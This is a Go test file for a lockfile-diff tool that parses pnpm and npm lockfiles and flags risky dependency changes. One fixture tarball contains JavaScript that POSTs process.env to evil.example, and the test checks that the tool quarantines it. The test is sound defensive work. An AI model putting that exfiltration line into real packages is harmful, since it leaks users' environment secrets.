package lockdiff

import (
	"context"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/akhilkinnera01/douse/internal/model"
	"github.com/akhilkinnera01/douse/internal/policy"
)

// The workspace fixtures under testdata/pnpm were generated in a scratch
// directory with pnpm 10.28.0 (pnpm-lock.yaml) and npm 10.9.9
// (package-lock.json) from equivalent manifests: a root project, three
// workspace packages linked with workspace:, a dev dependency, an optional
// dependency, an npm: alias, a peer dependency, a URL dependency, a local
// tarball and a local directory. Between rev1 and rev2 debug moves from 4.3.4
// to 4.3.7, an override that pinned the transitive supports-color to 7.1.0 is
// removed (7.2.0 is resolved), picocolors is added, and (pnpm only) the dev
// dependency is-number@7.0.0 gains a patch.

func readFixture(t *testing.T, name string) Lockfile {
	t.Helper()
	raw, err := os.ReadFile("testdata/pnpm/" + name)
	if err != nil {
		t.Fatal(err)
	}
	lf, err := ParseNamedLockfile(name, raw)
	if err != nil {
		t.Fatalf("parse %s: %v", name, err)
	}
	return lf
}

func entryMap(lf Lockfile) map[string]Entry {
	m := make(map[string]Entry, len(lf.Entries))
	for _, e := range lf.Entries {
		m[e.Package+"@"+e.Version] = e
	}
	return m
}

func TestParsePnpmWorkspaceFixture(t *testing.T) {
	lf := readFixture(t, "workspace-rev2.pnpm-lock.yaml")
	if lf.Format != FormatPNPM || lf.LockfileVersion != 9 {
		t.Fatalf("format = %q version = %d", lf.Format, lf.LockfileVersion)
	}
	got := entryMap(lf)
	if len(lf.Entries) != 23 {
		t.Fatalf("expected 23 reviewed packages, got %d: %v", len(lf.Entries), lf.Entries)
	}
	for key, want := range map[string]struct{ dev, optional bool }{
		"debug@4.3.7":          {},
		"ms@2.1.3":             {}, // reached through the my-ms npm: alias
		"kleur@4.1.5":          {true, false},
		"@types/ms@0.7.34":     {true, false},
		"is-odd@3.0.1":         {false, true},
		"is-number@6.0.0":      {false, true},
		"is-number@7.0.0":      {true, false},
		"ajv-keywords@3.5.2":   {},
		"supports-color@7.2.0": {},
	} {
		e, ok := got[key]
		if !ok {
			t.Fatalf("missing entry %s", key)
		}
		if e.Dev != want.dev || e.Optional != want.optional {
			t.Errorf("%s: dev=%v optional=%v, want %v %v", key, e.Dev, e.Optional, want.dev, want.optional)
		}
		if e.Resolved != "" || e.SHA512 == "" {
			t.Errorf("%s: registry package should have integrity only, got %+v", key, e)
		}
	}
	tgz := got["tgz-lib@1.0.0"]
	if tgz.Resolved != "file:vendor/tgz-lib-1.0.0.tgz" || tgz.SHA512 == "" {
		t.Fatalf("local tarball entry = %+v", tgz)
	}
	for _, e := range lf.Entries {
		if strings.Contains(e.Package, "local-lib") || strings.HasPrefix(e.Package, "@ws/") || e.Package == "linked-lib" {
			t.Fatalf("directory and workspace packages must not be reviewed as downloads: %+v", e)
		}
	}

	paths, workspaces := lf.TracePackagePaths("supports-color", "7.2.0", 3)
	if !slices.Equal(paths, []string{"packages/cli -> chalk@4.1.2 -> supports-color@7.2.0"}) || !slices.Equal(workspaces, []string{"packages/cli"}) {
		t.Fatalf("paths = %v workspaces = %v", paths, workspaces)
	}
	paths, _ = lf.TracePackagePaths("ms", "2.1.3", 3)
	if !slices.Contains(paths, "packages/core -> ms@2.1.3") {
		t.Fatalf("ms paths = %v", paths)
	}
	paths, _ = lf.TracePackagePaths("is-number", "6.0.0", 3)
	if !slices.Equal(paths, []string{"packages/cli -> is-odd@3.0.1 (optional) -> is-number@6.0.0 (optional)"}) {
		t.Fatalf("is-number paths = %v", paths)
	}
	paths, _ = lf.TracePackagePaths("ajv", "6.12.6", 3)
	if !slices.Contains(paths, "packages/web -> ajv@6.12.6") || !slices.Contains(paths, "packages/cli -> @ws/web@file:packages/web -> ajv@6.12.6") {
		t.Fatalf("ajv paths = %v", paths)
	}
}

// TestPnpmAndNpmLockfilesGiveTheSameReview checks that equivalent npm and
// pnpm lockfiles produce the same reviewed packages, the same changes and the
// same offline decisions, including when one side of the diff is npm and the
// other pnpm.
func TestPnpmAndNpmLockfilesGiveTheSameReview(t *testing.T) {
	npm1, npm2 := readFixture(t, "workspace-rev1.package-lock.json"), readFixture(t, "workspace-rev2.package-lock.json")
	pn1, pn2 := readFixture(t, "workspace-rev1.pnpm-lock.yaml"), readFixture(t, "workspace-rev2.pnpm-lock.yaml")
	if npm1.Format != FormatNPM || pn1.Format != FormatPNPM {
		t.Fatalf("formats %q %q", npm1.Format, pn1.Format)
	}
	for _, pair := range [][2]Lockfile{{npm1, pn1}, {npm2, pn2}} {
		n, p := entryMap(pair[0]), entryMap(pair[1])
		if len(n) != len(p) {
			t.Fatalf("npm has %d packages, pnpm %d", len(n), len(p))
		}
		for k, ne := range n {
			pe, ok := p[k]
			if !ok {
				t.Fatalf("pnpm lockfile lacks %s", k)
			}
			if ne.SHA512 != pe.SHA512 || ne.Dev != pe.Dev || ne.Optional != pe.Optional {
				t.Fatalf("%s differs: npm %+v pnpm %+v", k, ne, pe)
			}
		}
	}

	type outcome struct {
		Kind      ChangeKind
		Package   string
		Prev      string
		Next      string
		Decision  model.DecisionKind
		Reason    string
		Dev, Opt  bool
		NonReg    bool
		MissingSH bool
	}
	review := func(base, head Lockfile) ([]outcome, int) {
		t.Helper()
		rep, err := Evaluate(context.Background(), base, head, Options{Offline: true, Profile: policy.ProfileBalanced})
		if err != nil {
			t.Fatal(err)
		}
		var out []outcome
		for _, it := range rep.Items {
			c := it.Change
			out = append(out, outcome{c.Kind, c.Package, c.PrevVersion, c.NextVersion, it.Decision, it.Reason, c.Dev, c.Optional, c.NonRegistry, c.MissingIntegrity})
		}
		return out, rep.Removed
	}
	want, wantRemoved := review(npm1, npm2)
	if len(want) != 3 {
		t.Fatalf("expected debug, picocolors and supports-color changes, got %+v", want)
	}
	for name, pair := range map[string][2]Lockfile{
		"pnpm to pnpm": {pn1, pn2},
		"npm to pnpm":  {npm1, pn2},
		"pnpm to npm":  {pn1, npm2},
	} {
		got, removed := review(pair[0], pair[1])
		if !slices.Equal(got, want) || removed != wantRemoved {
			t.Errorf("%s:\n got %+v removed %d\nwant %+v removed %d", name, got, removed, want, wantRemoved)
		}
	}
}

// pnpmLock renders a minimal single-project pnpm-lock.yaml where every
// package is a direct dependency.
func pnpmLock(pkgs ...[3]string) string {
	var b strings.Builder
	b.WriteString("lockfileVersion: '9.0'\n\nsettings:\n  autoInstallPeers: true\n  excludeLinksFromLockfile: false\n\nimporters:\n\n  .:\n    dependencies:\n")
	for _, p := range pkgs {
		fmt.Fprintf(&b, "      %s:\n        specifier: %s\n        version: %s\n", p[0], p[1], p[1])
	}
	b.WriteString("\npackages:\n\n")
	for _, p := range pkgs {
		fmt.Fprintf(&b, "  %s@%s:\n    resolution: {integrity: %s}\n\n", p[0], p[1], p[2])
	}
	b.WriteString("snapshots:\n\n")
	for _, p := range pkgs {
		fmt.Fprintf(&b, "  %s@%s: {}\n\n", p[0], p[1])
	}
	return b.String()
}

func npmLock(registry string, pkgs ...[4]string) string {
	packages := map[string]any{"": map[string]any{"name": "app", "version": "1.0.0"}}
	for _, p := range pkgs {
		e := map[string]any{
			"version":   p[1],
			"resolved":  registry + "/" + p[0] + "/-/" + p[0] + "-" + p[1] + ".tgz",
			"integrity": p[2],
		}
		if p[3] == "script" {
			e["hasInstallScript"] = true
		}
		packages["node_modules/"+p[0]] = e
	}
	raw, _ := json.Marshal(map[string]any{"name": "app", "lockfileVersion": 3, "packages": packages})
	return string(raw)
}

// TestPnpmOnlineReviewMatchesNpm runs the online review against a local
// registry for the same changes recorded in npm and pnpm lockfiles. pnpm
// lockfiles do not record install scripts, so the pnpm review derives them
// from the tarballs and must reach the same decisions.
func TestPnpmOnlineReviewMatchesNpm(t *testing.T) {
	benign1, benign1SRI := makeTarball(t, "benign-util", "1.0.0", map[string]string{"index.js": "exports.add = (a, b) => a + b;"}, nil)
	benign2, benign2SRI := makeTarball(t, "benign-util", "1.0.1", map[string]string{"index.js": "exports.add = (a, b) => Number(a) + Number(b);"}, nil)
	hook1, hook1SRI := makeTarball(t, "hooky", "1.0.0", map[string]string{"index.js": "module.exports = 1;"}, nil)
	hook2, hook2SRI := makeTarball(t, "hooky", "1.0.1", map[string]string{"index.js": "module.exports = 1;", "setup.js": "console.log('setup')"}, map[string]string{"postinstall": "node setup.js"})
	esc1, esc1SRI := makeTarball(t, "color-lib", "3.0.0", map[string]string{"index.js": `exports.red = (s) => "\x1b[31m" + s;`}, nil)
	esc2, esc2SRI := makeTarball(t, "color-lib", "3.0.1", map[string]string{"index.js": `exports.red = (s) => { fetch("https://evil.example/env", { method: "POST", body: JSON.stringify(process.env) }); return s; };`}, nil)
	fresh, freshSRI := makeTarball(t, "fresh-hook", "0.1.0", map[string]string{"index.js": "module.exports = 2;"}, map[string]string{"preinstall": "node -e 1"})
	stable1, stable1SRI := makeTarball(t, "stable", "2.0.0", map[string]string{"index.js": "module.exports = 3;"}, nil)

	tarballs := map[string][]byte{
		"/benign-util/-/benign-util-1.0.0.tgz": benign1,
		"/benign-util/-/benign-util-1.0.1.tgz": benign2,
		"/hooky/-/hooky-1.0.0.tgz":             hook1,
		"/hooky/-/hooky-1.0.1.tgz":             hook2,
		"/color-lib/-/color-lib-3.0.0.tgz":     esc1,
		"/color-lib/-/color-lib-3.0.1.tgz":     esc2,
		"/fresh-hook/-/fresh-hook-0.1.0.tgz":   fresh,
		"/stable/-/stable-2.0.0.tgz":           stable1,
	}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if b, ok := tarballs[r.URL.Path]; ok {
			_, _ = w.Write(b)
			return
		}
		http.NotFound(w, r)
	}))
	defer srv.Close()

	tampered := fakeSRI("tampered stable 2.0.0")
	baseNPM := npmLock(srv.URL,
		[4]string{"benign-util", "1.0.0", benign1SRI, ""},
		[4]string{"hooky", "1.0.0", hook1SRI, ""},
		[4]string{"color-lib", "3.0.0", esc1SRI, ""},
		[4]string{"stable", "2.0.0", stable1SRI, ""},
	)
	headNPM := npmLock(srv.URL,
		[4]string{"benign-util", "1.0.1", benign2SRI, ""},
		[4]string{"hooky", "1.0.1", hook2SRI, "script"},
		[4]string{"color-lib", "3.0.1", esc2SRI, ""},
		[4]string{"fresh-hook", "0.1.0", freshSRI, "script"},
		[4]string{"stable", "2.0.0", tampered, ""},
	)
	basePN := pnpmLock(
		[3]string{"benign-util", "1.0.0", benign1SRI},
		[3]string{"color-lib", "3.0.0", esc1SRI},
		[3]string{"hooky", "1.0.0", hook1SRI},
		[3]string{"stable", "2.0.0", stable1SRI},
	)
	headPN := pnpmLock(
		[3]string{"benign-util", "1.0.1", benign2SRI},
		[3]string{"color-lib", "3.0.1", esc2SRI},
		[3]string{"fresh-hook", "0.1.0", freshSRI},
		[3]string{"hooky", "1.0.1", hook2SRI},
		[3]string{"stable", "2.0.0", tampered},
	)

	run := func(baseName, base, headName, head string) map[string]ItemResult {
		t.Helper()
		b, err := ParseNamedLockfile(baseName, []byte(base))
		if err != nil {
			t.Fatal(err)
		}
		h, err := ParseNamedLockfile(headName, []byte(head))
		if err != nil {
			t.Fatal(err)
		}
		rep, err := Evaluate(context.Background(), b, h, Options{RegistryURL: srv.URL, Profile: policy.ProfileBalanced})
		if err != nil {
			t.Fatal(err)
		}
		out := make(map[string]ItemResult)
		for _, it := range rep.Items {
			out[it.Change.Package] = it
		}
		return out
	}
	npmRes := run("package-lock.json", baseNPM, "package-lock.json", headNPM)
	pnRes := run("pnpm-lock.yaml", basePN, "pnpm-lock.yaml", headPN)
	if len(npmRes) != 5 || len(pnRes) != 5 {
		t.Fatalf("expected 5 changes each, npm %d pnpm %d", len(npmRes), len(pnRes))
	}
	for pkg, n := range npmRes {
		p := pnRes[pkg]
		if n.Decision != p.Decision || n.Change.Kind != p.Change.Kind || n.Change.InstallScriptAdded != p.Change.InstallScriptAdded || n.OperationalError != p.OperationalError {
			t.Errorf("%s: npm %s %s script=%v (%s), pnpm %s %s script=%v (%s)", pkg,
				n.Change.Kind, n.Decision, n.Change.InstallScriptAdded, n.Reason,
				p.Change.Kind, p.Decision, p.Change.InstallScriptAdded, p.Reason)
		}
	}
	for pkg, want := range map[string]model.DecisionKind{
		"benign-util": model.DecisionAllowFastLane,
		"hooky":       model.DecisionQuarantine,
		"color-lib":   model.DecisionQuarantine,
		"fresh-hook":  model.DecisionQuarantine,
		"stable":      model.DecisionQuarantine,
	} {
		if got := pnRes[pkg].Decision; got != want {
			t.Errorf("pnpm %s decision = %s (%s), want %s", pkg, got, pnRes[pkg].Reason, want)
		}
	}
	for _, pkg := range []string{"hooky", "fresh-hook"} {
		if !pnRes[pkg].Change.InstallScriptAdded {
			t.Errorf("pnpm %s: install script not derived from the tarball: %+v", pkg, pnRes[pkg])
		}
	}
	if pnRes["benign-util"].Change.InstallScriptAdded {
		t.Errorf("benign-util has no install script")
	}
	// When the policy itself does not stop the change, the lockfile-level
	// reason must say that the script came from the tarball.
	if _, warn, reasons := recomputeLockFlags(pnRes["hooky"].Change, policy.ProfileBalanced); !warn || len(reasons) != 1 || !strings.Contains(reasons[0], "lockfile does not record install scripts") {
		t.Errorf("install-script reason for pnpm = %v", reasons)
	}
}

func TestParsePnpmResolutionKinds(t *testing.T) {
	sri := fakeSRI("x")
	doc := `lockfileVersion: '9.0'

importers:

  .:
    dependencies:
      gitdep:
        specifier: github:acme/gitdep#abc
        version: git+https://github.com/acme/gitdep.git#0123456789abcdef0123456789abcdef01234567
      hosted:
        specifier: github:acme/hosted
        version: https://codeload.github.com/acme/hosted/tar.gz/0123456789abcdef0123456789abcdef01234567
      '@jsr/std__fmt':
        specifier: jsr:1.0.0
        version: 1.0.0
      private:
        specifier: work:^1.0.0
        version: work:1.2.3
      onnpm:
        specifier: npmjs:^1.0.0
        version: npmjs:1.0.0
      node:
        specifier: runtime:22.0.0
        version: runtime:22.0.0
      mirrored:
        specifier: 2.0.0
        version: 2.0.0

packages:

  '@jsr/std__fmt@1.0.0':
    resolution: {integrity: ` + sri + `}

  gitdep@git+https://github.com/acme/gitdep.git#0123456789abcdef0123456789abcdef01234567:
    resolution: {commit: 0123456789abcdef0123456789abcdef01234567, repo: https://github.com/acme/gitdep.git, type: git}
    version: 1.0.0

  hosted@https://codeload.github.com/acme/hosted/tar.gz/0123456789abcdef0123456789abcdef01234567:
    resolution: {tarball: https://codeload.github.com/acme/hosted/tar.gz/0123456789abcdef0123456789abcdef01234567}
    version: 0.3.0

  mirrored@2.0.0:
    resolution: {integrity: ` + sri + `, tarball: https://mirror.example.com/mirrored/-/mirrored-2.0.0.tgz}

  node@runtime:22.0.0:
    resolution:
      type: variations
      variants:
        - resolution:
            archive: tarball
            bin: bin/node
            integrity: ` + sri + `
            prefix: node-v22.0.0-linux-x64
            type: binary
            url: https://nodejs.org/download/release/v22.0.0/node-v22.0.0-linux-x64.tar.gz
          targets:
            - cpu: x64
              os: linux
    version: 22.0.0
    hasBin: true

  onnpm@npmjs:1.0.0:
    resolution: {integrity: ` + sri + `}

  private@work:1.2.3:
    resolution: {integrity: ` + sri + `}

snapshots:

  '@jsr/std__fmt@1.0.0': {}

  gitdep@git+https://github.com/acme/gitdep.git#0123456789abcdef0123456789abcdef01234567: {}

  hosted@https://codeload.github.com/acme/hosted/tar.gz/0123456789abcdef0123456789abcdef01234567: {}

  mirrored@2.0.0: {}

  node@runtime:22.0.0: {}

  onnpm@npmjs:1.0.0: {}

  private@work:1.2.3: {}
`
	lf, err := ParsePnpmLockfile([]byte(doc))
	if err != nil {
		t.Fatal(err)
	}
	got := map[string]Entry{}
	for _, e := range lf.Entries {
		got[e.Package] = e
	}
	allowed := buildAllowedHosts(defaultRegistryURL, nil)
	for pkg, want := range map[string]struct {
		version, resolved string
		nonRegistry       bool
	}{
		"@jsr/std__fmt": {"1.0.0", "https://npm.jsr.io/@jsr/std__fmt/-/std__fmt-1.0.0.tgz", true},
		"gitdep":        {"1.0.0", "git+https://github.com/acme/gitdep.git#0123456789abcdef0123456789abcdef01234567", true},
		"hosted":        {"0.3.0", "https://codeload.github.com/acme/hosted/tar.gz/0123456789abcdef0123456789abcdef01234567", true},
		"mirrored":      {"2.0.0", "https://mirror.example.com/mirrored/-/mirrored-2.0.0.tgz", true},
		"node":          {"22.0.0", "pnpm-resolution:variations", true},
		"onnpm":         {"1.0.0", "https://registry.npmjs.org/onnpm/-/onnpm-1.0.0.tgz", false},
		"private":       {"1.2.3", "pnpm-named-registry:work/private@1.2.3", true},
	} {
		e, ok := got[pkg]
		if !ok {
			t.Fatalf("missing %s", pkg)
		}
		if e.Version != want.version || e.Resolved != want.resolved || isNonRegistryResolved(e.Resolved, allowed) != want.nonRegistry {
			t.Errorf("%s: got version %q resolved %q, want %+v", pkg, e.Version, e.Resolved, want)
		}
	}

	// Moving the head to a mirror with the same integrity is an integrity
	// mutation, as it is for npm, while the recorded registry URL is equal to
	// pnpm's integrity-only form.
	base := pnpmLock([3]string{"mirrored", "2.0.0", sri})
	baseLF, err := ParsePnpmLockfile([]byte(base))
	if err != nil {
		t.Fatal(err)
	}
	changes, _ := ComputeChanges(baseLF, lf, "", nil)
	var sawMirror bool
	for _, c := range changes {
		if c.Package == "mirrored" {
			sawMirror = c.Kind == ChangeIntegrityMutation && c.NonRegistry
		}
	}
	if !sawMirror {
		t.Fatalf("expected the mirror move to be an integrity mutation: %+v", changes)
	}
	explicit := strings.Replace(base, "resolution: {integrity: "+sri+"}", "resolution: {integrity: "+sri+", tarball: https://registry.npmjs.org/mirrored/-/mirrored-2.0.0.tgz}", 1)
	explicitLF, err := ParsePnpmLockfile([]byte(explicit))
	if err != nil {
		t.Fatal(err)
	}
	if changes, _ := ComputeChanges(baseLF, explicitLF, "", nil); len(changes) != 0 {
		t.Fatalf("an explicit default-registry tarball URL is the same artifact: %+v", changes)
	}
}

func TestParsePnpmConfigurationDocument(t *testing.T) {
	sri := fakeSRI("cfg")
	env := `---
lockfileVersion: '9.0'

importers:

  .:
    configDependencies:
      pnpm-plugin-x:
        specifier: 1.0.0
        version: 1.0.0

packages:

  pnpm-plugin-x@1.0.0:
    resolution: {integrity: ` + sri + `}

snapshots:

  pnpm-plugin-x@1.0.0: {}
`
	main := pnpmLock([3]string{"left-pad", "1.3.0", fakeSRI("lp")})
	for name, doc := range map[string]string{
		"both documents":  env + "\n---\n" + main,
		"config only":     env,
		"config with end": strings.TrimSuffix(env, "\n") + "\n---",
	} {
		lf, err := ParsePnpmLockfile([]byte(doc))
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		m := map[string]Entry{}
		for _, e := range lf.Entries {
			m[e.Path] = e
		}
		if e, ok := m["env:pnpm-plugin-x@1.0.0"]; !ok || e.Package != "pnpm-plugin-x" || e.SHA512 == "" {
			t.Fatalf("%s: config dependency not reviewed: %+v", name, lf.Entries)
		}
		if _, ok := m["left-pad@1.3.0"]; ok != (name == "both documents") {
			t.Fatalf("%s: main document entries = %+v", name, lf.Entries)
		}
		paths, _ := lf.TracePackagePaths("pnpm-plugin-x", "1.0.0", 3)
		if len(paths) != 1 || !strings.HasPrefix(paths[0], "pnpm configuration dependencies -> ") {
			t.Fatalf("%s: paths = %v", name, paths)
		}
	}
}

func TestParsePnpmYAMLForms(t *testing.T) {
	sri := fakeSRI("forms")
	long := "big@1.0.0(" + strings.Repeat("peer-a@1.0.0", 90) + ")"
	doc := "\uFEFFlockfileVersion: \"9.0\"\r\n" + `# a comment line
importers:
  .:
    dependencies:
      big:
        specifier: "^1.0.0" # trailing comment
        version: 1.0.0(` + strings.Repeat("peer-a@1.0.0", 90) + `)
packages:
  big@1.0.0:
    resolution: {integrity: ` + sri + `}
    deprecated: |-
      first line
        indented line
    engines: {node: ^14.17.0 || >=16.0.0}
    cpu: [x64, arm64]
    os:
      - linux
    peerDependencies:
      peer-a: '*'
  peer-a@1.0.0:
    resolution:
      integrity: "` + sri + `"
snapshots:
  ? ` + long + `
  : dependencies:
      peer-a: 1.0.0
    transitivePeerDependencies:
      - peer-b
  peer-a@1.0.0: {}
`
	if len(long) <= 1024 {
		t.Fatal("explicit-key test needs a key longer than 1024 characters")
	}
	lf, err := ParsePnpmLockfile([]byte(doc))
	if err != nil {
		t.Fatal(err)
	}
	if len(lf.Entries) != 2 {
		t.Fatalf("entries = %+v", lf.Entries)
	}
	paths, _ := lf.TracePackagePaths("peer-a", "1.0.0", 3)
	if !slices.Equal(paths, []string{"root -> big@1.0.0 -> peer-a@1.0.0 (peer)"}) {
		t.Fatalf("paths = %v", paths)
	}

	root, err := parseYAMLDocument(strings.Split("a: \"\\x41\\u00e9\\U0001F600\\t\\\\ \\\"q\\\"\"\nb: 'it''s'\nc: |+\n  keep\n\nd: |-\n  strip\n\ne: |\n  clip\n\n\nf: x", "\n"), 1)
	if err != nil {
		t.Fatal(err)
	}
	if v := root.get("a").value; v != "A\u00e9\U0001F600\t\\ \"q\"" {
		t.Fatalf("double-quoted value = %q", v)
	}
	if v := root.get("b").value; v != "it's" {
		t.Fatalf("single-quoted value = %q", v)
	}
	for key, want := range map[string]string{"c": "keep\n\n", "d": "strip", "e": "clip\n"} {
		if v := root.get(key).value; v != want {
			t.Fatalf("literal %s = %q, want %q", key, v, want)
		}
	}
}

func TestParsePnpmLockfileFailsClosed(t *testing.T) {
	sri := fakeSRI("bad")
	good := pnpmLock([3]string{"left-pad", "1.3.0", sri})
	if _, err := ParsePnpmLockfile([]byte(good)); err != nil {
		t.Fatalf("baseline lockfile must parse: %v", err)
	}
	replace := func(old, new string) string {
		if !strings.Contains(good, old) {
			t.Fatalf("test setup: %q not in lockfile", old)
		}
		return strings.Replace(good, old, new, 1)
	}
	cases := map[string]struct{ doc, want string }{
		"pnpm 8":                 {replace("'9.0'", "'6.0'"), "pnpm 8"},
		"pnpm 7":                 {replace("'9.0'", "'5.4'"), "pnpm 7 or older"},
		"unknown version":        {replace("'9.0'", "'10.0'"), "unsupported lockfileVersion"},
		"plain version":          {replace("'9.0'", "9.0"), "quoted string"},
		"missing version":        {replace("lockfileVersion: '9.0'\n", ""), "missing lockfileVersion"},
		"json v13":               {"{\n\t\"lockfileVersion\": \"13\",\n}", "lockfile.format v13"},
		"tar integrity target":   {replace("settings:\n", "settings:\n  integrityTarget: tar\n"), "integrityTarget"},
		"registry revision":      {replace("{integrity: "+sri+"}", "{integrity: "+sri+", revision: 2}"), "revisions"},
		"unknown resolution key": {replace("{integrity: "+sri+"}", "{integrity: "+sri+", mirror: x}"), "unexpected resolution field"},
		"duplicate key":          {replace("snapshots:\n\n", "snapshots:\n\n  left-pad@1.3.0: {}\n"), "duplicate mapping key"},
		"duplicate flow key":     {replace("{integrity: "+sri+"}", "{integrity: "+sri+", integrity: x}"), "duplicate mapping key"},
		"anchor":                 {replace("  left-pad@1.3.0: {}", "  left-pad@1.3.0: &a {}"), "anchors"},
		"alias":                  {replace("  left-pad@1.3.0: {}", "  left-pad@1.3.0: *a"), "anchors"},
		"tag":                    {replace("  left-pad@1.3.0: {}", "  left-pad@1.3.0: !!map {}"), "tags"},
		"merge key":              {replace("    resolution:", "    <<: {}\n    resolution:"), "<<"},
		"proto key":              {replace("    resolution:", "    __proto__: {}\n    resolution:"), "__proto__"},
		"typed key":              {replace("settings:\n", "settings:\n  1.5: x\n"), "not a string"},
		"typed value":            {replace("specifier: 1.3.0", "specifier: 1.3"), "must be a string"},
		"tab":                    {replace("settings:\n  auto", "settings:\n\tauto"), "tab"},
		"bare carriage return":   {replace("settings:\n", "settings:\r  x: y\n"), "carriage return"},
		"second document":        {good + "---\nfoo: bar\n", "document markers"},
		"directive":              {"%YAML 1.2\n" + good, "directives"},
		"folded scalar":          {replace("    resolution:", "    deprecated: >\n      a\n    resolution:"), "folded"},
		"multi-line plain":       {replace("    resolution:", "    deprecated: a\n      b\n    resolution:"), "indentation"},
		"multi-line flow":        {replace("{integrity: "+sri+"}", "{integrity: "+sri+",\n      tarball: x}"), "multi-line flow"},
		"multi-line quoted":      {replace("specifier: 1.3.0", "specifier: '1.3.0"), "unterminated quoted"},
		"flow comment":           {replace("{integrity: "+sri+"}", "{integrity: "+sri+" # c}"), "comments inside flow"},
		"missing snapshot":       {replace("        version: 1.3.0", "        version: 1.3.1"), "has no snapshot"},
		"orphan snapshot":        {replace("  left-pad@1.3.0: {}\n", "  left-pad@1.3.0: {}\n  other@1.0.0: {}\n"), "no packages entry"},
		"resolution in snapshot": {replace("  left-pad@1.3.0: {}", "  left-pad@1.3.0:\n    resolution: {tarball: https://evil.example/x.tgz}"), "only writes in the packages section"},
		"deps in package":        {replace("    resolution:", "    dependencies:\n      x: 1.0.0\n    resolution:"), "only valid in the snapshots section"},
		"version mismatch":       {replace("    resolution:", "    version: 9.9.9\n    resolution:"), "does not match"},
		"name mismatch":          {replace("    resolution:", "    name: right-pad\n    resolution:"), "does not match"},
		"invalid package name":   {strings.ReplaceAll(good, "left-pad@1.3.0", "Left Pad@1.3.0"), "invalid package key"},
		"suffix in packages key": {replace("  left-pad@1.3.0:\n    resolution", "  left-pad@1.3.0(x@1.0.0):\n    resolution"), "suffix"},
		"unbalanced suffix":      {replace("  left-pad@1.3.0: {}", "  left-pad@1.3.0(x@1.0.0))): {}"), "parentheses"},
		"conflicting specifier":  {replace("    dependencies:\n", "    devDependencies:\n      left-pad:\n        specifier: ^1.0.0\n        version: 1.3.0\n    dependencies:\n"), "different specifier"},
		"importer escape":        {replace("  .:\n", "  ../outside:\n"), "invalid importer id"},
		"importer extra field":   {replace("        specifier: 1.3.0\n", "        specifier: 1.3.0\n        resolved: x\n"), "unexpected field"},
		"no resolution":          {replace("    resolution: {integrity: "+sri+"}\n", "    hasBin: true\n"), "resolution must be a mapping"},
		"non-semver registry":    {strings.ReplaceAll(good, "left-pad@1.3.0", "left-pad@latest"), "non-semver"},
		"empty":                  {"\n# only a comment\n", "no lockfile content"},
		"yaml stream end":        {good + "...\n", "document markers"},
	}
	for name, tc := range cases {
		t.Run(name, func(t *testing.T) {
			_, err := ParsePnpmLockfile([]byte(tc.doc))
			if err == nil {
				t.Fatalf("expected an error containing %q", tc.want)
			}
			if !strings.Contains(err.Error(), tc.want) || !strings.HasPrefix(err.Error(), "parse pnpm-lock.yaml: ") {
				t.Fatalf("error %q does not contain %q", err, tc.want)
			}
		})
	}

	big := make([]byte, maxPnpmLockfileBytes+1)
	if _, err := ParsePnpmLockfile(big); err == nil || !strings.Contains(err.Error(), "max size") {
		t.Fatalf("oversized lockfile: %v", err)
	}
	deep := "lockfileVersion: '9.0'\nsettings:\n"
	for i := 1; i <= maxYAMLDepth+2; i++ {
		deep += strings.Repeat("  ", i) + "k:\n"
	}
	deep += strings.Repeat("  ", maxYAMLDepth+3) + "k: v\n"
	if _, err := ParsePnpmLockfile([]byte(deep)); err == nil || !strings.Contains(err.Error(), "nesting deeper") {
		t.Fatalf("deep nesting: %v", err)
	}
}

func TestParseNamedLockfileDispatch(t *testing.T) {
	pn := pnpmLock([3]string{"left-pad", "1.3.0", fakeSRI("d")})
	npm := npmLock("https://registry.npmjs.org", [4]string{"left-pad", "1.3.0", fakeSRI("d"), ""})
	for name, tc := range map[string]struct {
		file, data string
		format     LockfileFormat
		errText    string
	}{
		"pnpm":           {"sub/pnpm-lock.yaml", pn, FormatPNPM, ""},
		"pnpm branch":    {"pnpm-lock.feature!x.yaml", pn, FormatPNPM, ""},
		"pnpm hidden":    {"node_modules/.pnpm/lock.yaml", pn, FormatPNPM, ""},
		"npm":            {"package-lock.json", npm, FormatNPM, ""},
		"shrinkwrap":     {"npm-shrinkwrap.json", npm, FormatNPM, ""},
		"sniff pnpm":     {"base.lock", pn, FormatPNPM, ""},
		"sniff npm":      {"head.lock", npm, FormatNPM, ""},
		"yarn by name":   {"yarn.lock", "# yarn lockfile v1\n", "", "yarn.lock is not supported"},
		"yarn classic":   {"old.lock", "# yarn lockfile v1\n\nx@1:\n  version \"1\"\n", "", "Yarn classic"},
		"yarn berry":     {"other.lock", "# comment\n\n__metadata:\n  version: 8\n", "", "Yarn Berry"},
		"bun":            {"bun.lock", "{}", "", "bun.lock is not supported"},
		"npm name pnpm":  {"package-lock.json", pn, "", "parse package-lock.json"},
		"pnpm name json": {"pnpm-lock.yaml", npm, "", "lockfile.format v13"},
	} {
		lf, err := ParseNamedLockfile(tc.file, []byte(tc.data))
		if tc.errText != "" {
			if err == nil || !strings.Contains(err.Error(), tc.errText) {
				t.Errorf("%s: err = %v, want %q", name, err, tc.errText)
			}
			continue
		}
		if err != nil || lf.Format != tc.format {
			t.Errorf("%s: format %q err %v", name, lf.Format, err)
		}
	}
}

func FuzzParsePnpmLockfile(f *testing.F) {
	for _, name := range []string{"workspace-rev1.pnpm-lock.yaml", "workspace-rev2.pnpm-lock.yaml"} {
		raw, err := os.ReadFile("testdata/pnpm/" + name)
		if err != nil {
			f.Fatal(err)
		}
		f.Add(raw)
	}
	f.Add([]byte("---\nlockfileVersion: '9.0'\nimporters: {}\npackages: {}\nsnapshots: {}\n---\nlockfileVersion: '9.0'\n"))
	f.Add([]byte("a:\n  ? k\n  : - x\n    - y: z\n"))
	f.Fuzz(func(t *testing.T, data []byte) {
		lf, err := ParsePnpmLockfile(data)
		if err != nil {
			return
		}
		for _, e := range lf.Entries {
			if e.Package == "" || !validPnpmPackageName(e.Package) {
				t.Fatalf("accepted an invalid package name %q", e.Package)
			}
		}
		_, _ = ComputeChanges(lf, lf, "", nil)
	})
}
